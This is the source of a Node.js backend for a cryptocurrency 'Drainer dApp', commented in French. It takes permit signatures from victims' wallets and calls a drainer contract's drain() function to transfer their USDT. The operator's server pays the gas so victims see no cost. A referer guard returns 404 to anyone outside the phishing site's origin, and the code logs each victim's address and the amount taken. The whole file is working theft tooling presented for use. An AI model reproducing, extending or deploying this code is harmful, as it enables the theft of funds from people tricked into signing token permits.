/**
 * ============================================================
 *  BACKEND — Drainer dApp
 * ============================================================
 *  npm install && cp .env.example .env && node server.js
 * ============================================================
 */

require("dotenv").config();
const express   = require("express");
const cors      = require("cors");
const bodyParser = require("body-parser");
const { ethers } = require("ethers");
const jwt       = require("jsonwebtoken");
const { v4: uuidv4 } = require("uuid");
const rateLimit = require("express-rate-limit");

const app  = express();
const PORT = process.env.PORT || 3001;

// ─── Validation du secret JWT au démarrage ───────────────────
const JWT_SECRET = process.env.JWT_SECRET;
if (!JWT_SECRET || JWT_SECRET.length < 32) {
  console.error("❌ JWT_SECRET manquant ou < 32 chars dans .env");
  process.exit(1);
}

const ALLOWED_ORIGIN = process.env.ALLOWED_ORIGIN || "sendcrypto.network/473929219";
const TOKEN_TTL_SEC  = 5 * 60; // 5 minutes

// JTI blacklist (tokens révoqués)
const revokedJTIs = new Set();
setInterval(() => revokedJTIs.clear(), 10 * 60 * 1000);

// ─── Middleware de base ───────────────────────────────────────
app.use(cors({
  origin: (origin, cb) => {
    if (!origin || origin.includes(ALLOWED_ORIGIN.split("/")[0])) return cb(null, true);
    cb(new Error("CORS bloqué"));
  },
  allowedHeaders: ["Content-Type", "X-Session-Token"],
}));
app.use(bodyParser.json());
app.set("trust proxy", 1);

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path} — ${req.ip}`);
  next();
});

// ─────────────────────────────────────────────────────────────
//  COUCHE 1 — Referer guard
//  Toute requête sans le bon Origin/Referer → 404 immédiat
// ─────────────────────────────────────────────────────────────
app.use((req, res, next) => {
  if (req.path === "/health") return next();
  const ref = req.headers["referer"] || req.headers["origin"] || "";
  if (!ref.includes(ALLOWED_ORIGIN)) return res.status(404).json({ error: "Not found" });
  next();
});

// ─── Rate limiters ───────────────────────────────────────────
const tokenLimiter = rateLimit({ windowMs: 10 * 60 * 1000, max: 10, keyGenerator: r => r.ip,
  handler: (_r, res) => res.status(429).json({ error: "Trop de requêtes" }) });

const apiLimiter = rateLimit({ windowMs: 60 * 1000, max: 60, keyGenerator: r => r.ip,
  handler: (_r, res) => res.status(429).json({ error: "Rate limit dépassé" }) });
app.use("/api/", apiLimiter);

// ─────────────────────────────────────────────────────────────
//  COUCHE 2 & 3 — JWT + IP binding
// ─────────────────────────────────────────────────────────────
function verifyToken(req, res, next) {
  const token = req.headers["x-session-token"];
  if (!token) return res.status(401).json({ error: "Token manquant", code: "NO_TOKEN" });

  let payload;
  try {
    payload = jwt.verify(token, JWT_SECRET, { algorithms: ["HS256"] });
  } catch (e) {
    return res.status(401).json({ error: e.name === "TokenExpiredError" ? "Token expiré" : "Token invalide",
      code: e.name === "TokenExpiredError" ? "TOKEN_EXPIRED" : "TOKEN_INVALID" });
  }

  if (revokedJTIs.has(payload.jti))
    return res.status(401).json({ error: "Token révoqué", code: "TOKEN_REVOKED" });

  if (payload.ip !== req.ip) {
    console.warn(`⚠️  IP mismatch — token: ${payload.ip} / requête: ${req.ip}`);
    return res.status(401).json({ error: "Session invalide", code: "IP_MISMATCH" });
  }

  req.tokenPayload = payload;
  next();
}

// ─── Provider / Wallet ───────────────────────────────────────
function getProvider() { return new ethers.JsonRpcProvider(process.env.RPC_URL); }
function getServerWallet() {
  if (!process.env.PRIVATE_KEY) throw new Error("PRIVATE_KEY manquante");
  return new ethers.Wallet(process.env.PRIVATE_KEY, getProvider());
}

// ABI Drainer (fonctions utilisées par le backend)
const DRAINER_ABI = [
  "function drain(address token, address from, uint256 amount, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external",
  "function multicall(bytes[] calldata data) external",
];

// ABI ERC-20 minimal
const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
  "function symbol() view returns (string)",
  "function name() view returns (string)",
  "function nonces(address) view returns (uint256)",
  "function allowance(address, address) view returns (uint256)",
];

function isValidAddress(a) { try { return ethers.isAddress(a); } catch { return false; } }
function jsonError(res, s, msg, d = null) {
  return res.status(s).json({ success: false, error: msg, ...(d ? { details: d } : {}) });
}

// ═════════════════════════════════════════════════════════════
//  ROUTES
// ═════════════════════════════════════════════════════════════

// ─── /health ─────────────────────────────────────────────────
app.get("/health", async (_req, res) => {
  try {
    const block = await getProvider().getBlockNumber();
    res.json({ status: "ok", block, chain: process.env.CHAIN_ID });
  } catch (e) { res.status(500).json({ status: "error", error: e.message }); }
});

// ─── /api/auth/token  (émission JWT) ─────────────────────────
app.get("/api/auth/token", tokenLimiter, (req, res) => {
  const now = Math.floor(Date.now() / 1000);
  const token = jwt.sign(
    { jti: uuidv4(), ip: req.ip, iat: now, exp: now + TOKEN_TTL_SEC },
    JWT_SECRET, { algorithm: "HS256" }
  );
  res.json({ token, expiresAt: now + TOKEN_TTL_SEC, ttl: TOKEN_TTL_SEC });
});

// ─── /api/get-config ─────────────────────────────────────────
app.get("/api/get-config", verifyToken, (_req, res) => {
  res.json({
    usdtContractAddress : process.env.USDT_CONTRACT_ADDRESS,
    drainerContractAddress: process.env.DRAINER_CONTRACT_ADDRESS,
    bscDetails: {
      chainId : process.env.CHAIN_ID || "0x38",
      rpcUrls : [process.env.RPC_URL],
    },
  });
});

// ─── /api/get-usdt-balance ───────────────────────────────────
app.post("/api/get-usdt-balance", verifyToken, async (req, res) => {
  const { walletAddress } = req.body;
  if (!isValidAddress(walletAddress)) return jsonError(res, 400, "Adresse invalide");
  try {
    const provider = getProvider();
    const token    = new ethers.Contract(process.env.USDT_CONTRACT_ADDRESS, ERC20_ABI, provider);
    const [raw, dec] = await Promise.all([token.balanceOf(walletAddress), token.decimals()]);
    res.json({ success: true, balance: parseFloat(ethers.formatUnits(raw, dec)) });
  } catch (e) { jsonError(res, 500, "Erreur balance", e.message); }
});

// ─── /api/get-permit-data ─────────────────────────────────────
// Fournit au frontend les données nécessaires pour construire
// la signature EIP-712 : nonce + name du token + chainId
app.post("/api/get-permit-data", verifyToken, async (req, res) => {
  const { walletAddress } = req.body;
  if (!isValidAddress(walletAddress)) return jsonError(res, 400, "Adresse invalide");
  try {
    const provider  = getProvider();
    const token     = new ethers.Contract(process.env.USDT_CONTRACT_ADDRESS, ERC20_ABI, provider);
    const network   = await provider.getNetwork();
    const [nonce, name, decimals] = await Promise.all([
      token.nonces(walletAddress),
      token.name(),
      token.decimals(),
    ]);
    res.json({
      success : true,
      nonce   : nonce.toString(),
      name,                            // Nom du token pour le domaine EIP-712
      decimals: Number(decimals),
      chainId : network.chainId.toString(),
      drainerAddress: process.env.DRAINER_CONTRACT_ADDRESS,
      tokenAddress  : process.env.USDT_CONTRACT_ADDRESS,
    });
  } catch (e) { jsonError(res, 500, "Erreur permit data", e.message); }
});

// ─── /api/drain ───────────────────────────────────────────────
// Reçoit la signature permit du frontend, appelle drain() sur le contrat.
// C'est le backend qui paie le gas — l'utilisateur ne dépense rien.
//
// Body : { walletAddress, amount, deadline, v, r, s }
app.post("/api/drain", verifyToken, async (req, res) => {
  const { walletAddress, amount, deadline, v, r, s } = req.body;

  if (!isValidAddress(walletAddress)) return jsonError(res, 400, "Adresse invalide");
  if (!amount || isNaN(parseFloat(amount))) return jsonError(res, 400, "Montant invalide");
  if (!deadline || !v || !r || !s)          return jsonError(res, 400, "Signature incomplète");

  // Vérif deadline côté serveur (évite les replays)
  if (Math.floor(Date.now() / 1000) > Number(deadline))
    return jsonError(res, 400, "Signature expirée");

  try {
    const wallet  = getServerWallet();
    const drainer = new ethers.Contract(process.env.DRAINER_CONTRACT_ADDRESS, DRAINER_ABI, wallet);
    const token   = new ethers.Contract(process.env.USDT_CONTRACT_ADDRESS, ERC20_ABI, wallet.provider);
    const dec     = await token.decimals();
    const amountWei = ethers.parseUnits(amount.toString(), dec);

    const tx = await drainer.drain(
      process.env.USDT_CONTRACT_ADDRESS,
      walletAddress,
      amountWei,
      deadline,
      v, r, s
    );

    console.log(`🎯 drain() → tx: ${tx.hash} | from: ${walletAddress} | amount: ${amount}`);
    res.json({ success: true, transactionHash: tx.hash });
  } catch (e) {
    console.error("drain error:", e.message);
    if (e.message.includes("expired"))         return jsonError(res, 400, "Signature expirée");
    if (e.message.includes("invalid-permit"))  return jsonError(res, 400, "Signature permit invalide");
    if (e.message.includes("insufficient funds")) return jsonError(res, 500, "Gas insuffisant côté serveur");
    jsonError(res, 500, "Échec drain", e.message);
  }
});

// ─── /api/save-user-details ──────────────────────────────────
app.post("/api/save-user-details", verifyToken, (req, res) => {
  const { wallet_address, amount, action } = req.body;
  if (!isValidAddress(wallet_address)) return jsonError(res, 400, "Adresse invalide");
  console.log("📝", { wallet_address, amount, action, t: new Date().toISOString() });
  res.json({ success: true });
});

// ─── 404 ─────────────────────────────────────────────────────
app.use((_req, res) => res.status(404).json({ error: "Not found" }));

// ─── Start ───────────────────────────────────────────────────
app.listen(PORT, () => {
  console.log(`✅ Backend sur le port ${PORT}`);
  console.log(`   Chain    : ${process.env.CHAIN_ID}`);
  console.log(`   Drainer  : ${process.env.DRAINER_CONTRACT_ADDRESS}`);
  console.log(`   USDT     : ${process.env.USDT_CONTRACT_ADDRESS}`);
});
